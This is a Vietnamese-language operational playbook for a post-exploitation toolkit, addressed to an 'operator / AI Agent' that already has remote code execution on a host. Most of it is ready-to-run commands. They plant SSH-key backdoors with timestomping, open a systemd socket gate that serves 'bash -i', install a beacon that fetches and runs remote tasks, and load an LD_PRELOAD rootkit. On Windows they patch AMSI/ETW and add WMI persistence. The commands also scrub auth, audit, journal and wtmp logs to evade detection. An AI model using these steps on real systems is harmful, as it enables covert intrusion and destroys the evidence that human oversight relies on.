# Anti-Forensics & Reconnect Gate — Hướng dẫn thao tác (Tiếng Việt)

Tài liệu này là playbook cho operator / AI Agent sau khi đã có foothold (RCE)
trên một host Linux hoặc Windows trong engagement được cấp phép.

- **Script, comment, log message: toàn bộ tiếng Anh** (xem `README.md`).
- **Hướng dẫn thao tác: tiếng Việt** (file này).

Mục tiêu gồm ba phần, làm đúng thứ tự:

1. **Pre-stage** — dọn đường trước khi làm việc (log nhỏ lại, tắt audit, cài
   hider, cài persistence + gate).
2. **Làm việc** — hạn chế tạo file/phiên mới.
3. **Scrub** — xóa dấu vết, kiểm chứng lại, rồi **không chạm host nữa**.

---

## 1. Bản đồ file

```
tools/antiforensics/
├── af.py                 # Linux toolkit: inventory / scrub / journal / timestomp / fixdir / rootkit / harden
├── libhide.c             # LD_PRELOAD hider (ẩn file + process)
├── af.ps1                # Windows toolkit
├── Makefile              # build libhide.so
├── README.md             # mô tả kỹ thuật (tiếng Anh)
├── GUIDE.vi.md           # file này (tiếng Việt)
└── gate/
    ├── gate_listen.sh        # listener socat (không cần systemd)
    ├── gate-socket.socket    # systemd socket: không có process nào cho tới khi có kết nối
    ├── gate-socket.service
    ├── gate_beacon.sh        # beacon outbound: poll control endpoint, chạy 1 task, gửi kết quả về
    ├── gate-beacon.service
    ├── gate-beacon.timer
    ├── gate-beacon.env.example
    ├── gate_server.py        # control endpoint tối giản cho beacon (queue task + nhận kết quả)
    ├── open_gate.sh          # cài + mở cổng socket trong 1 lệnh
    ├── close_gate.sh         # đóng + gỡ cổng socket
    └── reconnect.sh          # phía operator: thử lần lượt các gate, vào shell
```

---

## 2. Trình tự chuẩn (đọc trước khi chạy bất cứ gì)

| Bước | Làm gì | Ai chạy |
|---|---|---|
| 0 | Chuẩn bị phía operator: ssh key, token, (tuỳ chọn) `gate_server.py` | Operator |
| 1 | Pre-stage trên host: `af.py harden`, build + cài `libhide.so` | Trên host (qua RCE) |
| 2 | Làm việc chính (recon/đọc file/…), càng ít file càng tốt | Trên host |
| 3 | Persistence: SSH key + gate (mục 4) | Trên host |
| 4 | **Test lại từ ngoài** — key/gate phải vào được trước khi dọn | Operator |
| 5 | Scrub: file → timestamp → wtmp/lastlog/btmp → auth/syslog → audit → journal → history | Trên host |
| 6 | Verify: `af.py inventory ...` phải về 0. Sau đó không chạm host nữa | Trên host |

> Quy tắc: **xóa file trước, dọn log sau** — vì xóa file lại sinh thêm log.
> `scrub`/`journal` đều có `--dry` để preview trước khi chạy thật.

---

## 3. Chuẩn bị phía operator (một lần)

```bash
# key dùng cho gate SSH
ssh-keygen -t ed25519 -f ~/.ssh/pwnix_bd -N '' -q
PUB=$(cat ~/.ssh/pwnix_bd.pub)

# token cho beacon gate (dùng chung giữa host và control endpoint)
openssl rand -hex 32
```

Nếu dùng Gate C (beacon), dựng control endpoint ở máy operator:

```bash
python3 gate/gate_server.py --host 0.0.0.0 --port 8443 --token <TOKEN> \
        --cert cert.pem --key key.pem      # bỏ --cert/--key nếu chỉ chạy lab HTTP
```

Endpoint của `gate_server.py` (đều cần header `X-Gate-Token: <TOKEN>`):

| method | path | ý nghĩa |
|---|---|---|
| POST | `/task?host=<ID>` | queue 1 đoạn bash cho host |
| GET | `/task?host=<ID>` | host lấy task ra (200 script / 204 rỗng) |
| POST | `/result?host=<ID>` | host gửi output về |
| GET | `/result?host=<ID>` | operator đọc output |
| GET | `/hosts` | danh sách host id đã liên hệ |

---

## 4. Linux — persistence + gate (chạy trên host sau khi RCE)

Giả sử đứng trong `tools/antiforensics/`.

### 4.1 Gate A — SSH key (cổng mặc định, luôn sẵn)

```bash
mkdir -p /root/.ssh && chmod 700 /root/.ssh
OLD=$(stat -c %y /root/.ssh/authorized_keys 2>/dev/null || true)
printf '%s\n' "$PUB" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
[ -n "$OLD" ] && touch -d "$OLD" /root/.ssh/authorized_keys
```

Muốn giới hạn theo IP:

```bash
printf 'from="10.0.0.5",no-agent-forwarding,no-X11-forwarding %s\n' "$PUB" >> /root/.ssh/authorized_keys
```

Kiểm tra trước khi cài: `auditctl -l | grep -Ei 'ssh|authorized_keys'`.
Nếu có watcher → đừng đụng `authorized_keys`, dùng cách của §4.1b.

#### 4.1b Cách kín hơn — `AuthorizedKeysFile` đường lạ

```bash
install -d -m 700 /usr/lib/systemd/.keys
printf '%s\n' "$PUB" > /usr/lib/systemd/.keys/root
chmod 600 /usr/lib/systemd/.keys/root

ENTRY=$(stat -c %y /etc/ssh/sshd_config)
sed -i 's|^#\?AuthorizedKeysFile.*|AuthorizedKeysFile .ssh/authorized_keys /usr/lib/systemd/.keys/%u|' /etc/ssh/sshd_config
sshd -t && systemctl reload ssh
touch -d "$ENTRY" /etc/ssh/sshd_config
```

Nhớ scrub log sau khi `reload ssh` (`Received SIGHUP`).

### 4.2 Gate B — socket gate (mở cổng khi cần, đóng khi xong)

Cơ chế: một systemd `.socket` giữ cổng; **không có process nào** cho tới khi
có client kết nối thì `gate-socket.service` mới chạy `bash -i` trên socket đó.

**Cài đặt + mở cổng (một lệnh):**

```bash
./gate/open_gate.sh 47821 systemd-networkd-helper
```

Script này: copy `gate-socket.socket` + `gate-socket.service` vào
`/etc/systemd/system/`, đổi `ListenStream` thành 47821, `daemon-reload`,
`enable --now ...socket`, và `ufw allow 47821/tcp` nếu có ufw.

Kiểm tra cổng đã mở:

```bash
systemctl is-active systemd-networkd-helper.socket     # -> active
ss -ltnp | grep 47821                                    # systemd đang listen
```

**Đóng cổng (một lệnh):**

```bash
./gate/close_gate.sh 47821 systemd-networkd-helper
```

**Từ máy operator (AI Agent) kết nối vào:**

```bash
socat - TCP:10.0.0.5:47821
# hoặc: nc 10.0.0.5 47821
```

> Cần `apt install socat` trên máy operator nếu dùng `socat`.
> Host bị NAT/firewall chặn vào thì dùng Gate C.

### 4.3 Gate C — outbound beacon (khi không mở được cổng vào)

Host chủ động gọi ra control endpoint mỗi 60 giây; không mở port nào.

```bash
install -m 755 gate/gate_beacon.sh /usr/local/lib/systemd/systemd-networkd-helper.sh
install -m 600 gate/gate-beacon.env.example /etc/systemd/system/gate-beacon.env
# sửa GATE_URL + GATE_TOKEN trong /etc/systemd/system/gate-beacon.env
cp gate/gate-beacon.service gate/gate-beacon.timer /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now gate-beacon.timer
systemctl list-timers | grep -i networkd
```

---

## 5. Reconnect — AI Agent vào lại server đã cài backdoor

Đây là playbook chính. Chạy từ máy operator.

### 5.1 Một lệnh

```bash
./gate/reconnect.sh 10.0.0.5
# -> thử lần lượt: ssh key (port 22) -> socket gate (47821) -> in hướng dẫn beacon
```

Biến môi trường điều khiển: `SSH_PORT`, `GATE_PORT`,
`KEY` (truyền tham số thứ 3), user (tham số thứ 2, mặc định `root`).

### 5.2 Từng gate — lệnh chính xác

**Gate A (SSH key):**

```bash
ssh -i ~/.ssh/pwnix_bd -o IdentitiesOnly=yes root@10.0.0.5
```

**Gate B (socket gate):**

```bash
socat - TCP:10.0.0.5:47821
# nếu trên host cổng chưa mở (vd. chưa enable sau reboot), mở bằng 1 lệnh ssh:
ssh -i ~/.ssh/pwnix_bd root@10.0.0.5 \
    'systemctl start systemd-networkd-helper.socket; ufw allow 47821/tcp'
```

**Gate C (beacon):** queue task rồi đọc kết quả sau ~1 chu kỳ (60 s):

```bash
cat > /tmp/task.sh <<'EOF'
id; hostname; uptime
EOF

curl -sS -X POST -H "X-Gate-Token: $GATE_TOKEN" \
  --data-binary @/tmp/task.sh \
  'https://<CONTROL>/task?host=<HOST_ID>'

# đợi timer chạy (<= 60s + timeout task), rồi lấy kết quả:
curl -sS -H "X-Gate-Token: $GATE_TOKEN" \
  'https://<CONTROL>/result?host=<HOST_ID>'
```

`HOST_ID` mặc định là `/etc/machine-id` của host (nếu không set `GATE_HOST`).
Lấy id bằng: `curl ... /hosts | jq` trên control endpoint.

### 5.3 Sau khi đã vào — việc phải kiểm tra

```bash
id; hostname; uptime
systemctl is-enabled systemd-networkd-helper.socket 2>/dev/null
systemctl is-active  systemd-networkd-helper.socket 2>/dev/null
ls -l /etc/ld.so.preload /etc/ld.so.hide 2>/dev/null
ls -l /root/.ssh/authorized_keys
systemctl list-timers | grep -i networkd
```

- Nếu gate B vừa mở để vào → **đóng lại sau khi xong**:
  `./gate/close_gate.sh 47821 systemd-networkd-helper` (hoặc `systemctl stop ...`).
- Nếu phiên vào bằng socket gate trên port mở → mọi hành động giáo tiếp
  trong phiên này **để lại log** (auth.log không có, nhưng journal có
  `systemd-logind`/`systemd` unit start). Scrub sau khi đóng gate.

---

## 6. Windows — tóm tắt

```powershell
# pre-stage
.\af.ps1 shrink-logs
.\af.ps1 disable-audit
.\af.ps1 patch-amsi
.\af.ps1 patch-etw

# mở cổng từ xa: WMI event subscription (fileless, sống qua reboot)
.\af.ps1 plant-wmi -Name SystemUpdate -Payload 'powershell -WIN 1 -nop -W hidden -noni -enc <B64>'

# hoặc scheduled task ẩn
.\af.ps1 plant-task -TaskName '\Microsoft\Windows\SystemRestore\SR' -Payload '...'

# sau khi xong
.\af.ps1 scrub-logs
.\af.ps1 clean-user
.\af.ps1 clean-prefetch
.\af.ps1 clean-usn
.\af.ps1 clean-shadows
.\af.ps1 clean-amcache
.\af.ps1 inventory -Marker '10.0.0.5','implant' -Hours 24
```

Reconnect Windows: dùng lại đúng command line đã cài trong WMI consumer /
scheduled task (PowerShell reverse/HTTP beacon), hoặc spin một listener bằng
`af.ps1`-payload. Không có gate socket kiểu systemd trên Windows.

---

## 7. Ubuntu — những chỗ khác bản chuẩn

| Chỗ | Ubuntu 20.04 | 22.04 | 24.04 |
|---|---|---|---|
| glibc → hook `stat` | 2.31 → dùng `__xstat` (đã có trong `libhide.c`) | 2.35 → `stat` | 2.39 → `stat` |
| `auditctl` | không có trên Desktop | như 20.04 | như 20.04 |
| `systemd-journal-remote` | gói riêng: `apt install systemd-journal-remote` | vậy | vậy |
| `/var/log/journal` | có nếu persistent; rỗng → `af.py journal --vacuum` | | |
| `/var/log/auth.log` | có (rsyslog); nếu không có → dùng journal | | |
| `/var/log/lastlog` | có | có | có thể vắng → script bỏ qua |

```bash
sudo apt-get install -y python3 build-essential e2fsprogs socat
sudo apt-get install -y auditd systemd-journal-remote   # tuỳ chọn
make                                                     # libhide.so
python3 af.py harden                                     # in "skip: missing auditctl" nếu thiếu, không chết
```

---

## 8. Scrub — lệnh theo thứ tự

```bash
# 0) xem trước
python3 af.py inventory -m '10.0.0.5' -m 'implant' -m 'x.php' --hours 24
python3 af.py scrub     -m '10.0.0.5' -m 'implant' -m 'x.php' --host '10.0.0.5' --dry

# 1) xóa file đã cắm
rm -f /var/www/html/uploads/x.php
python3 af.py fixdir /var/www/html/uploads

# 2) text logs + audit + wtmp + lastlog + btmp + history
python3 af.py scrub -m '10.0.0.5' -m 'implant' -m 'x.php' --host '10.0.0.5' --btmp

# 3) journal
python3 af.py journal -m '10.0.0.5' -m 'implant' -m 'x.php'
# nếu journal-remote không có: python3 af.py journal --vacuum

# 4) timestamp các file vừa đụng (authorized_keys, sshd_config, webshell đã xóa…)
python3 af.py timestomp /root/.ssh/authorized_keys --ref /etc/hostname
# ctime (nếu unmount được / chấp nhận debugfs):
python3 af.py timestomp /root/.ssh/authorized_keys --ref /etc/hostname --ctime

# 5) verify — phải về 0
python3 af.py inventory -m '10.0.0.5' -m 'implant' -m 'x.php' --hours 24
```

> **Đừng** truyền `--user root` cho `scrub` (điều kiện là OR → xóa mọi record
> login của root, kể cả của quản trị thật → lộ). Dùng `--host <IP>`.
> `wtmp` sửa **sau khi đã logout**; nếu còn phiên thì bản ghi DEAD_PROCESS
> append sau → scrub lại lần nữa từ kênh khác.

---

## 9. Những thứ không scrub được trên host

- Network: NGFW/NDR/DNS/DHCP/flow logs, TLS SNI, JA3.
- DC/IdP/cloud: 4624/4768/4769, CloudTrail, Entra sign-in.
- EDR/AV telemetry đã ship đi.
- Memory: pagefile/hiberfil/swap, crash dump, `/dev/shm`, core dump.
- `$MFT` / `$LogFile`: xóa USN không xóa MFT; timestomp qua API để lệch
  `$SI` vs `$FN`.
- Chính hành vi dọn: Windows 1102 nếu dùng `wevtutil cl` Security;
  `auditctl -e 0`; `auditd` bị disable; journal size bị đổi; có
  `/etc/ld.so.preload` — FIM/EDR bắt ngay.

Trên host có FIM (AIDE/Tripwire/osquery/EDR): **không** dùng global
`/etc/ld.so.preload`; dùng `Environment=LD_PRELOAD=...` trong unit, hoặc bỏ
rootkit, chỉ đặt tên file/process trông hợp lệ.

---

## 10. Checklist 1 trang

- [ ] Operator: `~/.ssh/pwnix_bd` + `PUB`; token; (nếu beacon) `gate_server.py` chạy.
- [ ] Host: `af.py harden` → `make` → `af.py rootkit install --so ./libhide.so --hide ...`.
- [ ] Persistence: SSH key (hoặc `AuthorizedKeysFile` đường lạ).
- [ ] Gate: `open_gate.sh` (B) và/hoặc `gate-beacon.timer` (C).
- [ ] Test từ ngoài: `gate/reconnect.sh <host>` phải vào được **trước khi scrub**.
- [ ] Scrub theo §8 (dry trước).
- [ ] `af.py inventory` về 0 → không chạm host nữa.
- [ ] Khi nào cần vào lại: chạy `gate/reconnect.sh <host>`; nếu gate B chưa
      arm → `ssh ... 'systemctl start <unit>.socket'`; nếu không có cổng vào →
      queue task qua beacon; xong thì `close_gate.sh`.
